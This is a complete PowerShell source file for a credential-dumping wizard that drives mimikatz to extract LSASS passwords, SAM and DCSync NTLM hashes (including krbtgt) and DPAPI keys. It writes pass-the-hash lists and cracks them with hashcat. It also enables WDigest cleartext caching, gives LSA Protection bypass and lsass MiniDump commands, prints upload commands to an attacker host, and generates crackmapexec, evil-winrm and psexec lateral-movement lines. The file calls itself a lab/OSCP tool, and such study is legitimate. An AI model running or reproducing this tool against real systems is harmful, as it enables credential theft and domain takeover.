<#
    markkatz.ps1  --  credential-dumping wizard, clean output on top of real mimikatz.exe
    Windows sibling of markpeas-win / markprobe. Does NOT reimplement LSASS/SAM/DPAPI
    extraction -- it drives the real mimikatz.exe engine and reformats its output into
    readable per-user tables, so you get mimikatz's tested extraction with none of the
    raw wall-of-text.

        Authorized security testing / OSCP / HTB lab use only.

    Usage:
        powershell -ep bypass -f markkatz.ps1 -Wizard
        powershell -ep bypass -f markkatz.ps1 -Module all -MimikatzPath .\mimikatz.exe
        powershell -ep bypass -f markkatz.ps1 -Module lsass -Json out.json
        powershell -ep bypass -f markkatz.ps1 -Auto              # non-interactive, runs everything
        powershell -ep bypass -f markkatz.ps1 -Auto -Wordlist rockyou.txt   # also auto-crack via hashcat
        powershell -ep bypass -f markkatz.ps1 -Man                         # print the manual mimikatz commands, run nothing
        powershell -ep bypass -f markkatz.ps1 -Module dcsync -DcsyncUser krbtgt   # needs DA/replication rights, NOT local admin
#>

[CmdletBinding()]
param(
    [string]$MimikatzPath = "",
    [ValidateSet("lsass", "sam", "dpapi", "all", "dcsync")]
    [string]$Module = "",
    [string]$DcsyncUser = "",
    [switch]$DcsyncAll,
    [switch]$Wizard,
    [switch]$Auto,
    [switch]$Man,
    [Alias("h")]
    [switch]$Help,
    [switch]$Exam,
    [switch]$NoColor,
    [switch]$SkipChecks,
    [string]$Json,
    [string]$HashFile,
    [string]$Wordlist,
    [string]$UploadUrl
)

if ($Help) {
    Write-Host "markkatz -- credential-dump wizard (mimikatz engine): LSASS/SAM/DPAPI + DCSync"
    Write-Host ""
    Write-Host "USAGE"
    Write-Host "  powershell -ep bypass -f markkatz.ps1 -Wizard"
    Write-Host "  powershell -ep bypass -f markkatz.ps1 -Module <lsass|sam|dpapi|all|dcsync>"
    Write-Host "  powershell -ep bypass -f markkatz.ps1 -Auto -Wordlist rockyou.txt"
    Write-Host "  powershell -ep bypass -f markkatz.ps1 -Module dcsync -DcsyncUser krbtgt"
    Write-Host "  powershell -ep bypass -f markkatz.ps1 -Man"
    Write-Host ""
    Write-Host "MODULES"
    Write-Host "  lsass   sekurlsa::logonpasswords   needs local admin (SeDebugPrivilege)"
    Write-Host "  sam     lsadump::sam                needs local admin"
    Write-Host "  dpapi   sekurlsa::dpapi              needs local admin"
    Write-Host "  all     all three of the above       needs local admin"
    Write-Host "  dcsync  lsadump::dcsync               needs DA/replication rights, NOT local admin"
    Write-Host ""
    Write-Host "OPTIONS"
    # Unary comma (,@(...)) on each row is required -- without it PowerShell
    # flattens the array-of-pairs into one flat list of strings when @()
    # collects statement output, silently turning $o[0]/$o[1] into character
    # indexing on a single string instead of the intended two-element pair.
    $opts = @(
        ,@("-Wizard",            "Interactive menu for module selection")
        ,@("-Auto",              "Force non-interactive (implied when stdin isn't a terminal)")
        ,@("-Man",                "Print the manual command sequence only; run nothing")
        ,@("-Help, -h",           "This screen")
        ,@("-DcsyncUser <name>",  "Account to sync (default krbtgt) when -Module dcsync")
        ,@("-DcsyncAll",          "Sync the whole domain instead of one account (large output)")
        ,@("-MimikatzPath <path>", "Path to mimikatz.exe (auto-discovered under C:\Tools if omitted)")
        ,@("-Json <path>",        "Write parsed results to a JSON file")
        ,@("-HashFile <path>",    "Where recovered NTLM hashes are written (default markkatz_hashes.txt)")
        ,@("-Wordlist <path>",    "If hashcat is on PATH, auto-crack and show cracked passwords")
        ,@("-UploadUrl <url>",    "Print ready-to-paste iwr -Method Put transfer commands")
        ,@("-SkipChecks",         "Skip the LSA Protection / Credential Guard / WDigest pre-checks")
        ,@("-Exam",                "Trim low-signal output (hides SHA1 lines)")
        ,@("-NoColor",             "Disable ANSI colour")
    )
    foreach ($o in $opts) { Write-Host ("  {0,-22}{1}" -f $o[0], $o[1]) }
    exit 0
}

$ErrorActionPreference = "SilentlyContinue"
$ProgressPreference    = "SilentlyContinue"

# ------------------------------------------------------------------ colour ----
function _c($t, $col) {
    if ($NoColor) { return $t }
    $map = @{ red=31; yel=33; grn=32; cyn=36; mag=35; wht=37; dim=90 }
    "$([char]27)[1;$($map[$col])m$t$([char]27)[0m"
}
function RED($t){_c $t 'red'}; function YEL($t){_c $t 'yel'}; function GRN($t){_c $t 'grn'}
function CYN($t){_c $t 'cyn'}; function MAG($t){_c $t 'mag'}; function DIM($t){_c $t 'dim'}
function Section($t) {
    Write-Host ""
    Write-Host (CYN ("== " + $t + " " + ("=" * [Math]::Max(2, 60 - $t.Length))))
}

# stdin is a terminal only when running interactively AND not forced with -Auto
$Interactive = (-not $Auto) -and ([Environment]::UserInteractive) -and (-not [Console]::IsInputRedirected)

# =============================================================== PRECHECKS ====
Write-Host (MAG "  ==== markkatz :: credential-dump wizard (mimikatz engine) ====")

$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).`
    IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
Write-Host "  user: $env:USERDOMAIN\$env:USERNAME   elevated: $isAdmin"
# Elevation warning is module-aware and printed after -Module is resolved
# (below) -- DCSync needs no local admin at all, just AD replication rights
# for your current domain identity plus network reach to a DC, so warning
# about SeDebugPrivilege here would be actively misleading for that module.

# Locate mimikatz.exe: explicit path -> same dir as this script -> PATH ->
# common OSCP/HTB Academy tool-drop locations (x64 preferred over Win32, since
# a 32-bit mimikatz can't read a 64-bit lsass.exe) -> bounded recursive search
# under C:\Tools. Auto-discovery is always printed, never silent.
if (-not $MimikatzPath) {
    $here = Join-Path (Split-Path -Parent $MyInvocation.MyCommand.Path) "mimikatz.exe"
    if (Test-Path $here) {
        $MimikatzPath = $here
    } else {
        $onPath = Get-Command mimikatz.exe -ErrorAction SilentlyContinue
        if ($onPath) { $MimikatzPath = $onPath.Source }
    }
    if (-not $MimikatzPath) {
        $commonPaths = @(
            "C:\Tools\mimikatz\x64\mimikatz.exe",
            "C:\Tools\mimikatz\mimikatz.exe",
            "C:\Tools\mimikatz\Win32\mimikatz.exe",
            "$env:USERPROFILE\Desktop\mimikatz.exe",
            "$env:USERPROFILE\Downloads\mimikatz.exe"
        )
        foreach ($p in $commonPaths) {
            if (Test-Path $p) { $MimikatzPath = $p; break }
        }
    }
    if (-not $MimikatzPath -and (Test-Path "C:\Tools")) {
        Write-Host (DIM "  mimikatz.exe not in the usual spots -- searching C:\Tools (bounded depth)...")
        $candidates = Get-ChildItem -Path "C:\Tools" -Filter "mimikatz.exe" -Recurse -Depth 3 -ErrorAction SilentlyContinue
        $found = $candidates | Where-Object { $_.FullName -match '\\x64\\' } | Select-Object -First 1
        if (-not $found) { $found = $candidates | Select-Object -First 1 }
        if ($found) { $MimikatzPath = $found.FullName }
    }
    if ($MimikatzPath) { Write-Host (DIM "  auto-discovered: $MimikatzPath") }
}
if ((-not $MimikatzPath -or -not (Test-Path $MimikatzPath)) -and $Interactive) {
    Write-Host (YEL "  [!] mimikatz.exe not found anywhere searched (script dir, PATH, C:\Tools, Desktop, Downloads).")
    $typed = Read-Host "      Type the full path to mimikatz.exe (or leave blank to give up)"
    if ($typed -and (Test-Path $typed)) { $MimikatzPath = $typed }
}
if (-not $MimikatzPath -or -not (Test-Path $MimikatzPath)) {
    Write-Host (RED "  [x] mimikatz.exe not found.")
    Write-Host (DIM "      Pass -MimikatzPath <path> directly, or drop mimikatz.exe next to this script.")
    exit 1
}
Write-Host (DIM "  engine: $MimikatzPath")

# =============================================================== -Man MODE ====
# Print the literal mimikatz command and run nothing -- no registry reads,
# no privilege::debug, nothing touched. For exam documentation, learning the
# manual technique, or a machine where the wrapper itself won't run.
if ($Man) {
    $hashBase = if ($HashFile) { $HashFile } else { "markkatz_hashes.txt" }
    Section "Manual Playbook (copy/paste -- nothing has been run)"
    Write-Host ""
    Write-Host (CYN "-- Credential dumping -- needs local admin, run FROM an elevated prompt --")
    Write-Host "  $MimikatzPath `"privilege::debug`" `"sekurlsa::logonpasswords`" `"lsadump::sam`" `"sekurlsa::dpapi`" `"exit`""
    Write-Host (DIM "  'Access is denied' / RtlAdjustPrivilege errors mean you are not local admin yet.")
    Write-Host ""
    Write-Host (CYN "-- DCSync -- needs DA/replication rights on YOUR domain identity, NOT local admin --")
    Write-Host "  $MimikatzPath `"lsadump::dcsync /user:krbtgt`" `"exit`""
    Write-Host (DIM "  Swap /user:krbtgt for any account, or /all /csv for the whole domain (large output).")
    Write-Host ""
    Write-Host (CYN "-- Transfer any NTLM hashes off-target, hashcat is almost never on a Windows box --")
    if ($UploadUrl) {
        Write-Host "  iwr -Method Put -InFile $hashBase -Uri $UploadUrl/$hashBase"
    } else {
        Write-Host "  iwr -Method Put -InFile $hashBase -Uri http://<kali-ip>:8000/upload/$hashBase"
    }
    Write-Host ""
    Write-Host (CYN "-- Crack on your attacker box --")
    Write-Host "  hashcat -m 1000 $hashBase /usr/share/wordlists/rockyou.txt --potfile-path katz.pot --quiet"
    Write-Host ""
    Write-Host (DIM "  markkatz -Man done. Nothing was executed.")
    exit 0
}

# =================================================================== WIZARD ====
if ($Wizard -or (-not $Module -and $Interactive)) {
    Write-Host ""
    Write-Host "  What do you want to pull?"
    Write-Host "    [1] LSASS logon creds  (sekurlsa::logonpasswords -- live sessions, cleartext if WDigest/SSP cached)"
    Write-Host "    [2] Local SAM hashes    (lsadump::sam -- needs local admin token)"
    Write-Host "    [3] DPAPI master keys   (sekurlsa::dpapi -- unlocks saved browser/wifi/RDP creds)"
    Write-Host "    [4] All of the above"
    Write-Host "    [5] DCSync             (lsadump::dcsync -- needs DA/replication rights, NOT local admin)"
    $choice = Read-Host "  Choice [4]"
    $Module = switch ($choice) {
        "1" { "lsass" }; "2" { "sam" }; "3" { "dpapi" }; "5" { "dcsync" }; default { "all" }
    }
    if ($Module -eq "dcsync" -and -not $DcsyncUser -and -not $DcsyncAll) {
        $du = Read-Host "  Username to sync (Enter for krbtgt, or type 'all' for the whole domain)"
        if ($du -match '^(?i)all$') { $DcsyncAll = $true } elseif ($du) { $DcsyncUser = $du } else { $DcsyncUser = "krbtgt" }
    }
} elseif (-not $Module) {
    $Module = "all"
}
if ($Module -eq "dcsync" -and -not $DcsyncAll -and -not $DcsyncUser) { $DcsyncUser = "krbtgt" }

$needsLocalAdmin = $Module -in @("lsass", "sam", "dpapi", "all")

if ($needsLocalAdmin -and -not $isAdmin) {
    Write-Host (YEL "  [!] Not running elevated -- sekurlsa/lsadump need SeDebugPrivilege as local admin.")
    Write-Host (DIM "      Re-launch from an elevated prompt: Start-Process powershell -Verb runAs")
}
if ($Module -eq "dcsync") {
    Write-Host (DIM "  DCSync needs no local admin -- it's a network call (MS-DRSR) authenticated as your")
    Write-Host (DIM "  current domain identity. It works only if that identity has replication rights")
    Write-Host (DIM "  (Domain Admins, or delegated Get-Changes/Get-Changes-All) and can reach a DC.")

    # Cheap pre-check: are we actually in a group that typically grants
    # replication rights? Only catches group membership, NOT rights delegated
    # directly via ACL on the domain object (Get-Changes/Get-Changes-All
    # granted to a specific user/group without Domain Admins membership) --
    # that needs an ACL query against the domain root, which this doesn't do.
    # Still runs the attempt either way; this is advance warning, not a gate.
    try {
        $currentId = [Security.Principal.WindowsIdentity]::GetCurrent()
        $privGroupSids = $currentId.Groups | Where-Object { $_.Value -match '-(512|519)$' }
        if ($privGroupSids) {
            Write-Host (GRN "  [ok] Current token includes a Domain/Enterprise Admins SID -- DCSync is likely to work.")
        } else {
            Write-Host (YEL "  [i] Current token has no Domain/Enterprise Admins SID -- DCSync will likely fail,")
            Write-Host (YEL "      UNLESS this account was separately delegated Get-Changes/Get-Changes-All rights")
            Write-Host (YEL "      (that's ACL-based, not group membership, and isn't checked here). Trying anyway.")
        }
    } catch {
        Write-Host (DIM "  [i] Couldn't check group membership -- trying DCSync anyway.")
    }
}

# ============================================================== ENV CHECKS ====
# These three catch failure modes that otherwise look identical to "no creds
# cached" for the LSASS-memory modules -- irrelevant to DCSync, which never
# touches local LSASS, so skipped entirely for that module.
if (-not $SkipChecks -and $needsLocalAdmin) {
    Section "Environment Checks"

    $lsaPPL = (Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa" -Name RunAsPPL -ErrorAction SilentlyContinue).RunAsPPL
    if ($lsaPPL -eq 1) {
        Write-Host (RED "  [!] LSA Protection (RunAsPPL) is ENABLED -- sekurlsa will fail to open lsass.exe.")
        Write-Host (DIM "      Bypass needs mimikatz's signed driver: 'privilege::debug' then '!+' then '!processprotect /process:lsass.exe /remove'")
        Write-Host (DIM "      Or dump offline: rundll32 comsvcs.dll, MiniDump <lsass pid> lsass.dmp full  -> parse with pypykatz/mimikatz minidump")
    } else {
        Write-Host (GRN "  [ok] LSA Protection (RunAsPPL) not enabled.")
    }

    $lsaCfgFlags = (Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\LSA" -Name LsaCfgFlags -ErrorAction SilentlyContinue).LsaCfgFlags
    $dgVBS = $null
    try { $dgVBS = (Get-CimInstance -Namespace root\Microsoft\Windows\DeviceGuard -ClassName Win32_DeviceGuard -ErrorAction Stop).SecurityServicesRunning } catch {}
    if ($lsaCfgFlags -in @(1, 2) -or ($dgVBS -contains 1)) {
        Write-Host (RED "  [!] Credential Guard appears ENABLED -- LSASS secrets live in an isolated VBS container; sekurlsa cannot read them.")
        Write-Host (DIM "      No mimikatz bypass exists for this. Look elsewhere: DPAPI blobs, files/registry, Kerberos tickets (Rubeus), NTLM relay.")
    } else {
        Write-Host (GRN "  [ok] Credential Guard not detected.")
    }

    $wdigest = (Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest" -Name UseLogonCredential -ErrorAction SilentlyContinue).UseLogonCredential
    if ($wdigest -eq 1) {
        Write-Host (GRN "  [ok] WDigest UseLogonCredential=1 -- cleartext passwords will be cached for logons going forward.")
    } else {
        Write-Host (YEL "  [i] WDigest UseLogonCredential is off (default since Win10/2012R2) -- cleartext won't show up unless another provider caches it.")
        if ($isAdmin -and $Interactive) {
            $flip = Read-Host "      Enable it now for future logons? Needs a fresh logon to take effect, not retroactive [y/N]"
            if ($flip -match '^[Yy]') {
                Set-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest" -Name UseLogonCredential -Value 1 -Type DWord
                Write-Host (DIM "      Set. Trigger or wait for a re-logon, then re-run markkatz -Module lsass.")
            }
        }
    }
}

# ============================================================= RUN MIMIKATZ ====
$cmds = New-Object System.Collections.Generic.List[string]
if ($Module -eq "dcsync") {
    if ($DcsyncAll) {
        $cmds.Add("lsadump::dcsync /all /csv")
    } else {
        $cmds.Add("lsadump::dcsync /user:$DcsyncUser")
    }
} else {
    $cmds.Add("privilege::debug")
    if ($Module -in @("lsass", "all")) { $cmds.Add("sekurlsa::logonpasswords") }
    if ($Module -in @("sam", "all"))   { $cmds.Add("lsadump::sam") }
    if ($Module -in @("dpapi", "all")) { $cmds.Add("sekurlsa::dpapi") }
}
$cmds.Add("exit")

Section "Running mimikatz ($Module)"
Write-Host (DIM "  $($cmds -join ' | ')")
$mkArgs = $cmds | ForEach-Object { "`"$_`"" }
$raw = & $MimikatzPath $mkArgs 2>$null | Out-String
if (-not $raw) {
    Write-Host (RED "  [x] mimikatz produced no output -- check the path/architecture (x86 vs x64) and elevation.")
    exit 1
}

# ================================================================== PARSING ====
function Get-Field($block, $name) {
    $m = [regex]::Match($block, "$name\s*[:=]\s*(.+)")
    if ($m.Success) { return $m.Groups[1].Value.Trim() }
    return $null
}

# Scope each parser to its own command's output only. mimikatz commands other
# than sekurlsa::logonpasswords -- notably sekurlsa::dpapi -- ALSO print an
# "Authentication Id :" header per session, so parsing lsass creds from the
# whole raw blob picks up phantom empty entries from those sections too.
function Get-Section($raw, $cmd) {
    $m = [regex]::Match($raw, "(?s)mimikatz\(commandline\)\s*#\s*$([regex]::Escape($cmd))\s*(.*?)(?=mimikatz\(commandline\)\s*#|\z)")
    if ($m.Success) { return $m.Groups[1].Value }
    return $raw   # fallback: unrecognised banner format, parse everything
}

$results = [ordered]@{ lsass = @(); sam = @(); dpapi = @(); dcsync = @() }

# --- sekurlsa::logonpasswords: split on each "Authentication Id :" block ------
if ($Module -in @("lsass", "all")) {
    $lsassRaw = Get-Section $raw "sekurlsa::logonpasswords"
    $blocks = [regex]::Split($lsassRaw, "(?=Authentication Id\s*:)")
    foreach ($b in $blocks) {
        if ($b -notmatch "Authentication Id\s*:") { continue }
        $user = Get-Field $b "User Name"
        $dom  = Get-Field $b "Domain"
        if (-not $user -or $user -in @("(null)", "")) { continue }
        if ($user -match "^(DWM-|UMFD-)") { continue }   # noise: window-manager / font-driver sessions

        $ntlm = [regex]::Match($b, "\*\s*NTLM\s*:\s*([0-9a-fA-F]{32})")
        $sha1 = [regex]::Match($b, "\*\s*SHA1\s*:\s*([0-9a-fA-F]{40})")
        $passMatches = [regex]::Matches($b, "\*\s*Password\s*:\s*(.+)") |
            Where-Object { $_.Groups[1].Value.Trim() -notin @("", "(null)") }
        $cleartext = if ($passMatches.Count -gt 0) { $passMatches[0].Groups[1].Value.Trim() } else { $null }

        $results.lsass += [pscustomobject]@{
            User = $user; Domain = $dom
            NTLM = $(if ($ntlm.Success) { $ntlm.Groups[1].Value } else { $null })
            SHA1 = $(if ($sha1.Success) { $sha1.Groups[1].Value } else { $null })
            Cleartext = $cleartext
        }
    }
    # de-dupe: same user/domain shows up once per logon session
    # @(...) wrap: piping zero objects through Sort-Object and reassigning
    # yields $null, not @() -- which then serializes to JSON `null` instead
    # of `[]` and breaks any consumer's @($x).Count back-conversion.
    $results.lsass = @($results.lsass | Sort-Object User, Domain, NTLM, Cleartext -Unique)
}

# --- lsadump::sam: RID / User / Hash NTLM lines -------------------------------
if ($Module -in @("sam", "all")) {
    $samRaw = Get-Section $raw "lsadump::sam"
    $samMatches = [regex]::Matches($samRaw, "RID\s*:\s*\S+\s*\((\d+)\)\s*[\r\n]+User\s*:\s*(\S+)[\s\S]*?Hash NTLM\s*:\s*([0-9a-fA-F]{32})")
    foreach ($m in $samMatches) {
        $results.sam += [pscustomobject]@{
            RID = $m.Groups[1].Value; User = $m.Groups[2].Value; NTLM = $m.Groups[3].Value
        }
    }
}

# --- sekurlsa::dpapi: per-masterkey GUID + sha1(key) --------------------------
if ($Module -in @("dpapi", "all")) {
    $dpapiRaw = Get-Section $raw "sekurlsa::dpapi"
    $dpMatches = [regex]::Matches($dpapiRaw, "(?i)\*?\s*GUID\s*:\s*\{?([0-9a-fA-F-]{36})\}?[\s\S]*?\*?\s*sha1\(key\)\s*:\s*([0-9a-fA-F]{40})")
    foreach ($m in $dpMatches) {
        $results.dpapi += [pscustomobject]@{ GUID = $m.Groups[1].Value; Sha1Key = $m.Groups[2].Value }
    }
    $results.dpapi = @($results.dpapi | Sort-Object GUID, Sha1Key -Unique)
}

# --- lsadump::dcsync: per-account "SAM Username" + "Hash NTLM" ----------------
# Same field labels mimikatz uses for lsadump::sam, since both share the same
# internal account-display routine -- reusing that regex shape, not guessing
# a new one. Handles both a single /user: account and the repeating blocks
# from /all uniformly via a global match.
if ($Module -eq "dcsync") {
    $dcDomain = $null
    $domainMatch = [regex]::Match($raw, "\[DC\]\s*'([^']+)'\s*will be the domain")
    if ($domainMatch.Success) { $dcDomain = $domainMatch.Groups[1].Value }
    if (-not $dcDomain) { $dcDomain = $env:USERDNSDOMAIN }

    $dcMatches = [regex]::Matches($raw, "SAM Username\s*:\s*(\S+)[\s\S]*?Hash NTLM\s*:\s*([0-9a-fA-F]{32})")
    foreach ($m in $dcMatches) {
        $results.dcsync += [pscustomobject]@{
            User = $m.Groups[1].Value; Domain = $dcDomain; NTLM = $m.Groups[2].Value
        }
    }
    $results.dcsync = @($results.dcsync | Sort-Object User, NTLM -Unique)
}

# ================================================================== OUTPUT =====
$totalHits = $results.lsass.Count + $results.sam.Count + $results.dpapi.Count + $results.dcsync.Count

if ($results.lsass.Count -gt 0) {
    Section "LSASS Logon Credentials"
    foreach ($r in $results.lsass) {
        $who = GRN "$($r.Domain)\$($r.User)"
        Write-Host "  $who"
        if ($r.Cleartext) { Write-Host "    $(RED 'cleartext') : $($r.Cleartext)" }
        if ($r.NTLM)      { Write-Host "    ntlm      : $($r.NTLM)" }
        if ($r.SHA1 -and -not $Exam) { Write-Host "    $(DIM "sha1      : $($r.SHA1)")" }
        if (-not $r.Cleartext -and -not $r.NTLM) { Write-Host "    $(DIM '(no usable secret in this session)')" }
    }
} elseif ($Module -in @("lsass", "all")) {
    Write-Host (DIM "  No LSASS credentials recovered (no cached logons, or not elevated/SeDebug).")
}

if ($results.sam.Count -gt 0) {
    Section "Local SAM Hashes"
    foreach ($r in $results.sam) {
        Write-Host "  $(GRN $r.User)  (RID $($r.RID))"
        Write-Host "    ntlm      : $($r.NTLM)"
        Write-Host "    $(DIM "crack     : hashcat -m 1000 $($r.NTLM) rockyou.txt")"
    }
} elseif ($Module -in @("sam", "all")) {
    Write-Host (DIM "  No SAM hashes recovered (needs local Administrator token).")
}

if ($results.dpapi.Count -gt 0) {
    Section "DPAPI Master Keys"
    foreach ($r in $results.dpapi) {
        Write-Host "  guid: $($r.GUID)"
        Write-Host "    sha1(key) : $($r.Sha1Key)"
        Write-Host "    $(DIM "next: dpapi::cred /in:<blob> /masterkey:<key>  (decrypt saved browser/wifi/RDP creds)")"
    }
} elseif ($Module -in @("dpapi", "all")) {
    Write-Host (DIM "  No DPAPI master keys recovered from memory.")
}

if ($results.dcsync.Count -gt 0) {
    Section "DCSync Results"
    # krbtgt = golden ticket material; *Admin* accounts are usually Domain
    # Admins or equivalent -- both are worth calling out above the rest.
    $highValue = @("krbtgt")
    foreach ($r in $results.dcsync) {
        $isHighValue = ($r.User -in $highValue) -or ($r.User -match "(?i)admin")
        $label = if ($isHighValue) { RED "HIGH VALUE" } else { "" }
        Write-Host "  $(GRN "$($r.Domain)\$($r.User)")  $label"
        Write-Host "    ntlm      : $($r.NTLM)"
    }
    if ($results.dcsync | Where-Object User -eq "krbtgt") {
        Write-Host ""
        Write-Host (RED "  [!] krbtgt hash recovered -- this is golden-ticket material. Handle/report with care.")
    }
} elseif ($Module -eq "dcsync") {
    Write-Host (DIM "  No DCSync results -- your domain identity likely lacks replication rights, or the DC is unreachable.")
}

$clear = $results.lsass | Where-Object Cleartext
$ntlmCreds = @($results.lsass | Where-Object NTLM) +
             @($results.sam | ForEach-Object { [pscustomobject]@{ User=$_.User; Domain=$env:COMPUTERNAME; NTLM=$_.NTLM } }) +
             @($results.dcsync | ForEach-Object { [pscustomobject]@{ User=$_.User; Domain=$_.Domain; NTLM=$_.NTLM } })
$ntlmCreds = @($ntlmCreds | Sort-Object User, Domain, NTLM -Unique)

# --------------------------------------------------------- hash file export ---
$cracked = @{}
if ($ntlmCreds.Count -gt 0) {
    if (-not $HashFile) { $HashFile = "markkatz_hashes.txt" }
    $ntlmCreds | ForEach-Object { "$($_.User):$($_.NTLM)" } | Sort-Object -Unique | Out-File -Encoding ascii $HashFile
    Write-Host (DIM "  wrote $($ntlmCreds.Count) NTLM hash(es) -> $HashFile  (hashcat -m 1000 $HashFile <wordlist>)")

    $pthFile = [IO.Path]::ChangeExtension($HashFile, ".pth.txt")
    $ntlmCreds | ForEach-Object { $_.NTLM } | Sort-Object -Unique | Out-File -Encoding ascii $pthFile
    Write-Host (DIM "  wrote pass-the-hash list -> $pthFile")

    # ------------------------------------------------------- hashcat auto-crack -
    # hashcat is almost never installed on a Windows target -- check regardless
    # of -Wordlist so we can point you at transferring the file off-target
    # instead of leaving that as a manual step to work out afterward.
    $hashcatExe = (Get-Command hashcat.exe -ErrorAction SilentlyContinue).Source
    $crackedLocally = $false
    if ($Wordlist -and $hashcatExe) {
        if (-not (Test-Path $Wordlist)) {
            Write-Host (YEL "  [i] -Wordlist path not found ($Wordlist) -- skipping auto-crack.")
        } else {
            Write-Host (DIM "  running hashcat -m 1000 against $pthFile ...")
            $potfile = [IO.Path]::ChangeExtension($HashFile, ".pot")
            & $hashcatExe -m 1000 $pthFile $Wordlist --potfile-path $potfile --quiet 2>$null | Out-Null
            if (Test-Path $potfile) {
                Get-Content $potfile | ForEach-Object {
                    $parts = $_ -split ':', 2
                    if ($parts.Count -eq 2) { $cracked[$parts[0].ToLower()] = $parts[1] }
                }
            }
            Write-Host (DIM "  hashcat done -- $($cracked.Count)/$($ntlmCreds.Count) hash(es) cracked.")
            $crackedLocally = $true
        }
    }

    if (-not $crackedLocally) {
        Write-Host ""
        if (-not $hashcatExe) {
            Write-Host (YEL "  [i] hashcat.exe isn't on this machine (expected -- targets rarely have it). Crack on your attacker box instead:")
        } else {
            Write-Host (YEL "  [i] No -Wordlist given -- pass one to crack here, or crack on your attacker box:")
        }
        if ($UploadUrl) {
            Write-Host "    $(DIM "-> iwr -Method Put -InFile $HashFile -Uri $UploadUrl/$HashFile")"
        } else {
            Write-Host "    $(DIM "-> copy $HashFile off-target (e.g. markserve upload), then: hashcat -m 1000 $HashFile <wordlist>")"
        }
    }
}

if ($Json) {
    $results | ConvertTo-Json -Depth 4 | Out-File -Encoding utf8 $Json
    Write-Host (DIM "  wrote $Json")
}

Section "Summary - Ranked Next Steps"
Write-Host "  $totalHits credential item(s) recovered across $Module."
if ($totalHits -eq 0) {
    Write-Host (DIM "  Raw mimikatz output follows in case parsing missed a non-standard format:")
    Write-Host (DIM ($raw -split "`n" | Select-Object -First 30 | Out-String))
} else {
    if ($clear) {
        Write-Host (RED "  HIGH-VALUE -- cleartext password(s):")
        foreach ($r in $clear) {
            Write-Host "    * $($r.Domain)\$($r.User) : $($r.Cleartext)"
            Write-Host "      $(DIM "-> crackmapexec smb <targets> -u $($r.User) -p '$($r.Cleartext)'")"
            Write-Host "      $(DIM "-> evil-winrm -i <target> -u $($r.User) -p '$($r.Cleartext)'")"
        }
    }
    if ($ntlmCreds) {
        Write-Host (YEL "  Pass-the-hash candidates:")
        foreach ($r in $ntlmCreds) {
            $crackedPw = $cracked[$r.NTLM.ToLower()]
            Write-Host "    * $($r.Domain)\$($r.User) : $($r.NTLM)$(if ($crackedPw) { "  $(GRN "cracked -> $crackedPw")" })"
            if ($crackedPw) {
                Write-Host "      $(DIM "-> crackmapexec smb <targets> -u $($r.User) -p '$crackedPw'")"
            } else {
                Write-Host "      $(DIM "-> crackmapexec smb <targets> -u $($r.User) -H $($r.NTLM)")"
                Write-Host "      $(DIM "-> impacket-psexec -hashes :$($r.NTLM) $($r.Domain)/$($r.User)@<target>")"
            }
        }
    }
    if ($results.dpapi) {
        Write-Host (CYN "  DPAPI keys recovered -- decrypt saved app secrets:")
        Write-Host "    $(DIM 'Chrome/Edge/Wifi/RDP creds decrypt with the matching GUID + master key above.')"
    }
    if (-not $clear -and -not $ntlmCreds -and -not $results.dpapi) {
        Write-Host (DIM "  Nothing directly reusable yet -- try elevating first (SeDebug/local admin) and re-run.")
    }
}

Write-Host ""
Write-Host (DIM "  markkatz done. Loot every cleartext/NTLM before you move laterally.")
